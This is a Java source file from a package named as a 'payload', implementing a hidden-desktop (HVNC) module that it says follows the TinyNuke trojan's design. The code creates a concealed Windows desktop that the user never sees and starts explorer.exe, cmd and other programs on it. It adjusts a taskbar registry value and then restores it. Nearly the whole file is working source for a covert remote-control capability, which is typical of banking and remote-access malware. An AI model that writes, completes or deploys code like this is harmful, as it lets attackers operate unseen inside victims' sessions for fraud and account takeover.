package dev.jbootstrap.payload.hvnc;

import java.util.concurrent.CopyOnWriteArrayList;
import java.util.List;

import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.Advapi32Util;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.User32;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HWND;
import com.sun.jna.platform.win32.WinDef.WORD;
import com.sun.jna.platform.win32.WinNT;
import com.sun.jna.platform.win32.WinReg;
import com.sun.jna.platform.win32.WinUser;

import dev.jbootstrap.payload.api.BootDiag;

/**
 * Hidden Win32 Desktop (TinyNuke / HiddenDesktop model).
 * Never {@code SwitchDesktop} — user's interactive desktop stays untouched.
 */
public final class HiddenDesktop implements AutoCloseable {

    public static final String DESKTOP_NAME = "jbootstrap_hvnc";

    private WinNT.HANDLE handle;
    /** TinyNuke uses bare desktop name in STARTUPINFO.lpDesktop */
    private final String desktopPath;
    private volatile int cachedW;
    private volatile int cachedH;
    private final List<Integer> childPids = new CopyOnWriteArrayList<>();

    public HiddenDesktop() {
        // CreateProcess requires "WindowStation\\Desktop" — bare name is unreliable on Win10/11.
        this.desktopPath = "WinSta0\\" + DESKTOP_NAME;
    }

    public static boolean isWindows() {
        return System.getProperty("os.name", "").toLowerCase().contains("win");
    }

    public void open() {
        if (!isWindows()) {
            throw new IllegalStateException("HVNC requires Windows");
        }
        Win32Extra.api();
        handle = openOrCreate(Win32Extra.GENERIC_ALL);
        if (!Win32Extra.isValid(handle)) {
            handle = openOrCreate(Win32Extra.DESKTOP_ALL);
        }
        if (!Win32Extra.isValid(handle)) {
            throw new IllegalStateException(
                    "CreateDesktopW/OpenDesktopW failed, GetLastError=" + Kernel32.INSTANCE.GetLastError()
                            + " loadErr=" + Win32Extra.loadError());
        }
        refreshMetrics();
    }

    private WinNT.HANDLE openOrCreate(int access) {
        WinNT.HANDLE h = Win32Extra.api().OpenDesktopW(DESKTOP_NAME, 0, true, access);
        if (Win32Extra.isValid(h)) {
            return h;
        }
        return Win32Extra.api().CreateDesktopW(DESKTOP_NAME, null, null, 0, access, null);
    }

    public WinNT.HANDLE handle() {
        return handle;
    }

    public String desktopPath() {
        return desktopPath;
    }

    /** ERROR_BUSY: thread already has windows/hooks, so SetThreadDesktop is refused. */
    private static final int ERROR_BUSY = 170;
    private static final int UOI_NAME = 2;

    public void bindThread() {
        if (!Win32Extra.isValid(handle)) {
            throw new IllegalStateException("desktop not open");
        }
        if (Win32Extra.api().SetThreadDesktop(handle)) {
            return;
        }
        int err = Kernel32.INSTANCE.GetLastError();
        // Shell thread already created HWNDs on this desktop. A second
        // SetThreadDesktop returns 170 even when the thread is already bound.
        if (err == ERROR_BUSY && threadOnNamedDesktop()) {
            return;
        }
        throw new IllegalStateException("SetThreadDesktop failed, error=" + err);
    }

    private boolean threadOnNamedDesktop() {
        WinNT.HANDLE cur = Win32Extra.api().GetThreadDesktop(Kernel32.INSTANCE.GetCurrentThreadId());
        if (!Win32Extra.isValid(cur)) {
            return false;
        }
        char[] buf = new char[128];
        com.sun.jna.ptr.IntByReference needed = new com.sun.jna.ptr.IntByReference();
        if (!Win32Extra.api().GetUserObjectInformationW(cur, UOI_NAME, buf, buf.length * 2, needed)) {
            return false;
        }
        int n = 0;
        while (n < buf.length && buf[n] != 0) {
            n++;
        }
        return DESKTOP_NAME.equalsIgnoreCase(new String(buf, 0, n));
    }

    public void refreshMetrics() {
        bindThread();
        cachedW = Math.max(800, User32.INSTANCE.GetSystemMetrics(WinUser.SM_CXSCREEN));
        cachedH = Math.max(600, User32.INSTANCE.GetSystemMetrics(WinUser.SM_CYSCREEN));
    }

    public int width() {
        if (cachedW <= 0) {
            refreshMetrics();
        }
        return cachedW;
    }

    public int height() {
        if (cachedH <= 0) {
            refreshMetrics();
        }
        return cachedH;
    }

    /**
     * TinyNuke startExplorer: TaskbarGlomLevel=2, CreateProcess explorer.exe on this desktop,
     * wait for Shell_TrayWnd, SHAppBarMessage ABS_ALWAYSONTOP.
     */
    public String bootFullShell() {
        boolean ok = launchExplorerShell();
        try {
            Thread.sleep(800);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
        return "explorer=" + ok + " windows=" + countWindows();
    }

    public boolean launchExplorerShell() {
        final String keyPath = "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced";
        final String valueName = "TaskbarGlomLevel";
        final int neverCombine = 2;
        Integer previous = null;
        try {
            if (Advapi32Util.registryValueExists(WinReg.HKEY_CURRENT_USER, keyPath, valueName)) {
                previous = Advapi32Util.registryGetIntValue(WinReg.HKEY_CURRENT_USER, keyPath, valueName);
            }
            Advapi32Util.registrySetIntValue(WinReg.HKEY_CURRENT_USER, keyPath, valueName, neverCombine);
        } catch (Throwable e) {
            BootDiag.log("hvnc TaskbarGlomLevel: " + e.getMessage());
        }

        String explorer = HvncApps.systemRoot() + "\\explorer.exe";
        boolean launched = launch(explorer, false);
        if (!launched) {
            launched = launch("explorer.exe", false);
        }

        HWND tray = null;
        for (int i = 0; i < 8; i++) {
            try {
                Thread.sleep(500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }
            bindThread();
            tray = Win32Extra.api().FindWindowW("Shell_TrayWnd", null);
            if (tray != null) {
                break;
            }
        }

        if (tray != null) {
            try {
                Win32Extra.APPBARDATA data = new Win32Extra.APPBARDATA();
                data.cbSize = new DWORD(data.size());
                data.hWnd = tray;
                data.lParam = new com.sun.jna.platform.win32.BaseTSD.ULONG_PTR(Win32Extra.ABS_ALWAYSONTOP);
                Win32Extra.shell().SHAppBarMessage(new DWORD(Win32Extra.ABM_SETSTATE), data);
                BootDiag.log("hvnc: Shell_TrayWnd found + AppBar set");
            } catch (Throwable e) {
                BootDiag.log("hvnc AppBar: " + e.getMessage());
            }
        } else {
            BootDiag.log("hvnc: Shell_TrayWnd not found (explorer may still show folder UI)");
        }

        try {
            if (previous != null) {
                Advapi32Util.registrySetIntValue(WinReg.HKEY_CURRENT_USER, keyPath, valueName, previous);
            }
        } catch (Throwable ignored) {
            /* ignore */
        }
        return launched;
    }

    public int countWindows() {
        bindThread();
        final int[] n = {0};
        HWND current = Win32Extra.api().GetTopWindow(null);
        if (current == null) {
            return 0;
        }
        current = Win32Extra.api().GetWindow(current, new DWORD(Win32Extra.GW_HWNDLAST));
        while (current != null) {
            if (Win32Extra.api().IsWindowVisible(current)) {
                n[0]++;
            }
            current = Win32Extra.api().GetWindow(current, new DWORD(Win32Extra.GW_HWNDPREV));
        }
        return n[0];
    }

    public boolean launch(String commandLine) {
        return launch(commandLine, false);
    }

    public boolean launch(String commandLine, boolean console) {
        if (!Win32Extra.isValid(handle) || commandLine == null || commandLine.isBlank()) {
            return false;
        }
        String cmd = prepareCommandLine(commandLine.trim());
        WinBase.STARTUPINFO si = new WinBase.STARTUPINFO();
        si.cb = new DWORD(si.size());
        si.lpDesktop = desktopPath; // TinyNuke: bare desktop name
        si.dwFlags = WinBase.STARTF_USESHOWWINDOW;
        si.wShowWindow = new WORD(WinUser.SW_SHOW);
        WinBase.PROCESS_INFORMATION pi = new WinBase.PROCESS_INFORMATION();
        int flags = console ? WinBase.CREATE_NEW_CONSOLE : 0;
        boolean ok = Kernel32.INSTANCE.CreateProcess(
                null, cmd, null, null, false, new DWORD(flags), null, null, si, pi);
        if (ok) {
            int pid = pi.dwProcessId != null ? pi.dwProcessId.intValue() : 0;
            if (pid > 0) {
                childPids.add(pid);
            }
            Kernel32.INSTANCE.CloseHandle(pi.hProcess);
            Kernel32.INSTANCE.CloseHandle(pi.hThread);
        }
        return ok;
    }

    public boolean launchResolved(String target) {
        if (target != null) {
            String t = target.trim();
            if (t.equalsIgnoreCase("explorer") || t.equalsIgnoreCase("shell") || t.equalsIgnoreCase("files")) {
                return launchExplorerShell();
            }
        }
        String resolved = HvncApps.resolve(target);
        if (resolved == null || resolved.isBlank()) {
            return false;
        }
        HvncApps.prepareLaunch(resolved);
        return launch(resolved, HvncApps.isConsoleApp(resolved));
    }

    static String prepareCommandLine(String commandLine) {
        if (commandLine.startsWith("\"")) {
            return commandLine;
        }
        int exe = commandLine.toLowerCase().indexOf(".exe");
        if (exe > 0 && commandLine.substring(0, exe + 4).contains(" ")) {
            return "\"" + commandLine.substring(0, exe + 4) + "\"" + commandLine.substring(exe + 4);
        }
        return commandLine;
    }

    public void launchShell() {
        launchExplorerShell();
    }

    public void launchCmd() {
        launchResolved("cmd");
    }

    private void killChildren() {
        for (Integer pid : childPids) {
            if (pid == null || pid <= 0) {
                continue;
            }
            WinNT.HANDLE proc = Kernel32.INSTANCE.OpenProcess(WinNT.PROCESS_TERMINATE, false, pid);
            if (proc != null) {
                Kernel32.INSTANCE.TerminateProcess(proc, 1);
                Kernel32.INSTANCE.CloseHandle(proc);
            }
        }
        childPids.clear();
    }

    @Override
    public void close() {
        killChildren();
        if (Win32Extra.isValid(handle)) {
            Win32Extra.api().CloseDesktop(handle);
            handle = null;
        }
    }
}
